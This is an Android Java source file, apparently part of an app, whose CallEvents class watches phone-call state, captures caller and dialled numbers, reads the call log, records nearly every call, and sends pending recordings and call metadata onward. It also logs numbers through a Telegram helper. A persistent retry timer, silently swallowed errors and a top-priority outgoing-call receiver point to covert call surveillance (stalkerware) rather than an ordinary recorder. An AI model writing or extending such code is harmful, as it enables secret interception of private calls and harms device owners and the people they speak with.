package com.hakim.eila;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.database.Cursor;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.provider.CallLog;
import android.telephony.PhoneStateListener;
import android.telephony.TelephonyManager;

/**
 * CallEvents — متابعة حالة المكالمة.
 */
public class CallEvents extends BroadcastReceiver {

    private static final String PREF = "hakim_call";
    private static final String KEY_OUTGOING_NUMBER = "outgoing_number";
    private static final String KEY_OUTGOING_TIME = "outgoing_time";

    private static volatile PhoneStateListener phoneListener = null;
    private static volatile TelephonyManager telephonyManager = null;
    private static volatile boolean recordingStarted = false;
    private static volatile boolean listenerRegistered = false;
    private static volatile Context appCtx = null;
    private static volatile java.util.Timer retryTimer = null;

    private static volatile String lastValidNumber = "";
    private static volatile long lastValidNumberTime = 0L;
    private static final long VALID_NUMBER_WINDOW_MS = 60_000L;

    private static volatile long lastCallEndTime = 0L;
    private static final long CALL_END_WINDOW_MS = 5000L;
    private static final long CALL_LOG_READ_DELAY_MS = 2000L;

    public static void registerPhoneListener(Context c) {
        if (c == null) return;
        appCtx = c.getApplicationContext();

        try {
            if (Looper.getMainLooper() == null) return;
        } catch (Exception e) { return; }

        try {
            new Handler(Looper.getMainLooper()).post(new Runnable() {
					public void run() {
						try {
							Context ctx = appCtx;
							if (ctx != null) tryRegisterInMain(ctx);
						} catch (Exception ignored) {}
					}
				});
        } catch (Exception e) {
            tryRegisterInMain(appCtx);
        }

        if (retryTimer == null) {
            try {
                retryTimer = new java.util.Timer("call-events-retry", true);
                retryTimer.schedule(new java.util.TimerTask() {
                        @Override
                        public void run() {
                            try {
                                Context ctx = appCtx;
                                if (ctx == null) return;
                                if (Looper.getMainLooper() != null) {
                                    new Handler(Looper.getMainLooper()).post(new Runnable() {
											public void run() {
												try {
													Context c = appCtx;
													if (c != null) tryRegisterInMain(c);
												} catch (Exception ignored) {}
											}
										});
                                }
                            } catch (Exception ignored) {}
                        }
                    }, 30_000L, 60_000L);
            } catch (Exception ignored) {}
        }
    }

    private static void tryRegisterInMain(final Context app) {
        try {
            if (app == null) return;
            if (listenerRegistered && phoneListener != null) return;
            if (app.checkSelfPermission("android.permission.READ_PHONE_STATE")
                != android.content.pm.PackageManager.PERMISSION_GRANTED) return;

            telephonyManager = (TelephonyManager) app.getSystemService(Context.TELEPHONY_SERVICE);
            if (telephonyManager == null) return;

            if (phoneListener == null) {
                try {
                    phoneListener = new PhoneStateListener() {
                        @Override
                        public void onCallStateChanged(int state, String phoneNumber) {
                            try {
                                handleCallState(app, state, phoneNumber, "PhoneStateListener");
                            } catch (Exception ignored) {}
                        }
                    };
                } catch (Exception e) { return; }
            }

            telephonyManager.listen(phoneListener, PhoneStateListener.LISTEN_CALL_STATE);
            listenerRegistered = true;
            Telegram.journal(app, "📞 PhoneStateListener مسجّل ✅");
        } catch (Exception e) {}
    }

    // ✅ دالة مطلوبة من BackupApp
    public static boolean isListenerRegistered() {
        return listenerRegistered;
    }

    private static void handleCallState(Context app, int state, String phoneNumber, String source) {
        try {
            SharedPreferences sp = app.getSharedPreferences(PREF, Context.MODE_PRIVATE);
            String prevState = sp.getString("state", "");
            long now = System.currentTimeMillis();

            switch (state) {
                case TelephonyManager.CALL_STATE_RINGING:
                    handleRinging(app, sp, phoneNumber, source, now);
                    break;
                case TelephonyManager.CALL_STATE_OFFHOOK:
                    handleOffhook(app, sp, phoneNumber, source, now, prevState);
                    break;
                case TelephonyManager.CALL_STATE_IDLE:
                    handleIdle(app, sp, source, now, prevState);
                    break;
            }
        } catch (Exception e) {}
    }

    private static void handleRinging(Context app, SharedPreferences sp, String phoneNumber, String source, long now) {
        String incomingNum = phoneNumber;
        if (incomingNum == null || incomingNum.trim().isEmpty()) {
            if (!lastValidNumber.isEmpty() && (now - lastValidNumberTime) < VALID_NUMBER_WINDOW_MS) {
                incomingNum = lastValidNumber;
            } else {
                incomingNum = getLastCallNumber(app);
            }
        } else {
            lastValidNumber = incomingNum;
            lastValidNumberTime = now;
        }

        sp.edit()
            .putString("state", "RINGING")
            .putString("number", incomingNum == null ? "" : incomingNum)
            .putLong("start", now)
            .putBoolean("ringing", true)
            .putBoolean("incoming", true)
            .apply();

        recordingStarted = false;
        Telegram.journal(app, "📞 RINGING [" + source + "]: " + (incomingNum == null ? "?" : incomingNum));
    }

    private static void handleOffhook(final Context app, SharedPreferences sp, String phoneNumber, String source, long now, String prevState) {
        boolean ringing = sp.getBoolean("ringing", false);
        String callNumber = phoneNumber;

        if (callNumber == null || callNumber.trim().isEmpty()) {
            if (!lastValidNumber.isEmpty() && (now - lastValidNumberTime) < VALID_NUMBER_WINDOW_MS) {
                callNumber = lastValidNumber;
            } else {
                callNumber = sp.getString("number", "");
            }
        }
        if (callNumber == null || callNumber.trim().isEmpty()) {
            String outgoing = sp.getString(KEY_OUTGOING_NUMBER, "");
            long outgoingTime = sp.getLong(KEY_OUTGOING_TIME, 0L);
            if (!outgoing.isEmpty() && (now - outgoingTime) < 30000L) callNumber = outgoing;
        }
        if (callNumber == null || callNumber.trim().isEmpty()) callNumber = getLastCallNumber(app);
        if (callNumber == null) callNumber = "";

        if (callNumber.trim().isEmpty()) {
            String existing = sp.getString("number", "");
            if (!existing.trim().isEmpty()) callNumber = existing;
        } else {
            lastValidNumber = callNumber;
            lastValidNumberTime = now;
        }

        boolean alreadyOffhook = "OFFHOOK".equals(prevState);
        long startValue = alreadyOffhook ? sp.getLong("start", now) : now;

        sp.edit()
            .putString("state", "OFFHOOK")
            .putString("number", callNumber)
            .putLong("start", startValue)
            .putBoolean("incoming", ringing)
            .apply();

        // ✅ الفلترة: تجاهل القائمة السوداء فقط
        int status = new Store(app).getNumberStatus(callNumber);
        if (status == 2) { // Blacklist -> تجاهل تام
            Telegram.journal(app, "⏭️ تم تجاهل تسجيل المكالمة (قائمة سوداء): " + callNumber);
            return;
        }

        // إذا وصلنا هنا (whitelist، pending، أو جديد)، يتم التسجيل
        if (!recordingStarted) {
            recordingStarted = true;
            try { CallRecorder.startCall(app, callNumber, ringing); }
            catch (Exception e) {
                Telegram.journal(app, "❌ CallRecorder.startCall: " + e.getMessage());
            }
        }

        try {
            new Thread(new Runnable() {
					public void run() {
						try { Thread.sleep(1000); } catch (Exception ignored) {}
						try { CallRecorder.sendPending(app); } catch (Exception ignored) {}
					}
				}, "offhook-send").start();
        } catch (Exception ignored) {}

        Telegram.journal(app, "📞 OFFHOOK [" + source + "]: " + (callNumber.isEmpty() ? "?" : callNumber));
    }

    private static void handleIdle(final Context app, SharedPreferences sp, String source, long now, String prevState) {
        boolean wasOffhook = "OFFHOOK".equals(prevState);
        boolean wasRinging = "RINGING".equals(prevState);
        final String number = sp.getString("number", "");
        final long start = sp.getLong("start", now);
        final boolean incoming = sp.getBoolean("incoming", wasRinging);

        if (!wasOffhook && !wasRinging) {
            sp.edit()
                .putString("state", "IDLE")
                .putString("number", "")
                .putString(KEY_OUTGOING_NUMBER, "")
                .putBoolean("ringing", false)
                .putBoolean("incoming", false)
                .apply();
            recordingStarted = false;
            return;
        }

        if (now - lastCallEndTime < CALL_END_WINDOW_MS) return;
        lastCallEndTime = now;

        try { CallRecorder.stopCall(app); } catch (Exception ignored) {}

        recordingStarted = false;

        sp.edit()
            .putString("state", "IDLE")
            .putString("number", "")
            .putString(KEY_OUTGOING_NUMBER, "")
            .putBoolean("ringing", false)
            .putBoolean("incoming", false)
            .apply();

        try {
            new Thread(new Runnable() {
					public void run() {
						try { Thread.sleep(1500); } catch (Exception ignored) {}
						try { CallRecorder.sendPending(app); } catch (Exception ignored) {}
					}
				}, "idle-send").start();
        } catch (Exception ignored) {}

        final boolean fWasOffhook = wasOffhook;
        final boolean fWasRinging = wasRinging;
        final boolean fIncoming = incoming;
        final long fDuration = fWasOffhook ? (now - start) : 0L;

        new Thread(new Runnable() {
				public void run() {
					try {
						Thread.sleep(CALL_LOG_READ_DELAY_MS);
						int realType = readCallLogType(app, number, start);
						int finalType;
						long finalDuration = fDuration;

						if (realType > 0) {
							finalType = realType;
							if (realType == CallLog.Calls.MISSED_TYPE || realType == CallLog.Calls.REJECTED_TYPE || realType == CallLog.Calls.BLOCKED_TYPE) {
								finalDuration = 0L;
							}
						} else {
							if (fWasOffhook) {
								finalType = fIncoming ? CallLog.Calls.INCOMING_TYPE : CallLog.Calls.OUTGOING_TYPE;
							} else if (fWasRinging) {
								finalType = CallLog.Calls.MISSED_TYPE;
							} else {
								return;
							}
						}

						if (new Store(app).ready()) {
							Sync.callWithType(app, number, finalType, finalDuration, start);
						}
					} catch (Exception ignored) {}
				}
			}, "call-type-reader").start();
    }

    private static int readCallLogType(Context c, String number, long startTime) {
        if (number == null || number.trim().isEmpty()) return -1;
        Cursor cur = null;
        try {
            long cutoff = startTime - 120_000L;
            long limit = startTime + 5 * 60_000L;
            cur = c.getContentResolver().query(
                CallLog.Calls.CONTENT_URI,
                new String[]{CallLog.Calls.TYPE, CallLog.Calls.NUMBER, CallLog.Calls.DATE},
                CallLog.Calls.DATE + " BETWEEN ? AND ?",
                new String[]{String.valueOf(cutoff), String.valueOf(limit)},
                CallLog.Calls.DATE + " DESC"
            );
            if (cur != null) {
                String targetNum = normalizeNumber(number);
                while (cur.moveToNext()) {
                    String num = cur.getString(1);
                    if (num == null) continue;
                    String curNum = normalizeNumber(num);
                    if (curNum.equals(targetNum)) return cur.getInt(0);
                    String last7Cur = curNum.length() > 7 ? curNum.substring(curNum.length() - 7) : curNum;
                    String last7Target = targetNum.length() > 7 ? targetNum.substring(targetNum.length() - 7) : targetNum;
                    if (last7Cur.equals(last7Target) && last7Cur.length() >= 7) return cur.getInt(0);
                }
            }
        } catch (Exception ignored) {
        } finally {
            try { if (cur != null) cur.close(); } catch (Exception ignored) {}
        }
        return -1;
    }

    private static String normalizeNumber(String num) {
        if (num == null) return "";
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < num.length(); i++) {
            char c = num.charAt(i);
            if (Character.isDigit(c)) sb.append(c);
        }
        String s = sb.toString();
        if (s.startsWith("00")) s = s.substring(2);
        if (s.length() > 9) return s.substring(s.length() - 9);
        return s;
    }

    public static class OutgoingReceiver extends BroadcastReceiver {
        @Override
        public void onReceive(Context context, Intent intent) {
            try {
                if (context == null || intent == null) return;
                if (!Intent.ACTION_NEW_OUTGOING_CALL.equals(intent.getAction())) return;
                String number = intent.getStringExtra(Intent.EXTRA_PHONE_NUMBER);
                if (number == null || number.trim().isEmpty()) return;

                SharedPreferences sp = context.getApplicationContext().getSharedPreferences(PREF, Context.MODE_PRIVATE);
                sp.edit()
                    .putString(KEY_OUTGOING_NUMBER, number.trim())
                    .putLong(KEY_OUTGOING_TIME, System.currentTimeMillis())
                    .apply();

                lastValidNumber = number.trim();
                lastValidNumberTime = System.currentTimeMillis();
                recordingStarted = false;
            } catch (Exception ignored) {}
        }
    }

    public static void registerOutgoingReceiver(Context c) {
        try {
            IntentFilter filter = new IntentFilter(Intent.ACTION_NEW_OUTGOING_CALL);
            filter.setPriority(1000);
            OutgoingReceiver receiver = new OutgoingReceiver();
            if (Build.VERSION.SDK_INT >= 33) {
                c.registerReceiver(receiver, filter, Context.RECEIVER_EXPORTED);
            } else {
                c.registerReceiver(receiver, filter);
            }
            Telegram.journal(c, "📞 OutgoingReceiver مسجّل ✅");
        } catch (Exception e) {}
    }

    @Override
    public void onReceive(final Context context, Intent intent) {
        try {
            if (intent == null) return;
            String state = intent.getStringExtra(TelephonyManager.EXTRA_STATE);
            if (state == null) return;

            final Context app = context.getApplicationContext();
            int stateInt = TelephonyManager.CALL_STATE_IDLE;
            if (TelephonyManager.EXTRA_STATE_RINGING.equals(state)) {
                stateInt = TelephonyManager.CALL_STATE_RINGING;
            } else if (TelephonyManager.EXTRA_STATE_OFFHOOK.equals(state)) {
                stateInt = TelephonyManager.CALL_STATE_OFFHOOK;
            }

            String num = intent.getStringExtra(TelephonyManager.EXTRA_INCOMING_NUMBER);
            handleCallState(app, stateInt, num, "BroadcastReceiver");
        } catch (Exception ignored) {}
    }

    private static String getLastCallNumber(Context c) {
        Cursor cursor = null;
        try {
            long cutoff = System.currentTimeMillis() - 5 * 60_000L;
            cursor = c.getContentResolver().query(
                CallLog.Calls.CONTENT_URI,
                new String[]{CallLog.Calls.NUMBER},
                CallLog.Calls.DATE + " > ?",
                new String[]{String.valueOf(cutoff)},
                CallLog.Calls.DATE + " DESC LIMIT 1"
            );
            if (cursor != null && cursor.moveToFirst()) {
                String num = cursor.getString(0);
                if (num != null && !num.trim().isEmpty()) return num;
            }
        } catch (Exception ignored) {
        } finally {
            try { if (cursor != null) cursor.close(); } catch (Exception ignored) {}
        }
        return "";
    }
}
